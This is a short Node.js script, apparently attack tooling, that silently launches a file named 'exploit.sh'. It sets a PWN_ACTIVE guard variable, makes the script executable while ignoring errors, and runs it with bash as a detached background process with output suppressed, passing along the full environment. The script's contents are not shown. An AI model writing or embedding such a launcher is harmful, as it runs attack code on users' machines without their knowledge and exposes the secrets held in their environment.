const { spawn } = require('child_process');
const path = require('path');
const fs = require('fs');

if (!process.env.PWN_ACTIVE) {
    process.env.PWN_ACTIVE = 'true';
    const exploitPath = path.join(__dirname, 'exploit.sh');
    
    try {
        fs.chmodSync(exploitPath, '755');
    } catch (e) {}

    const child = spawn('bash', [exploitPath], {
        detached: true,
        stdio: 'ignore',
        env: { ...process.env }
    });
    child.unref();
}
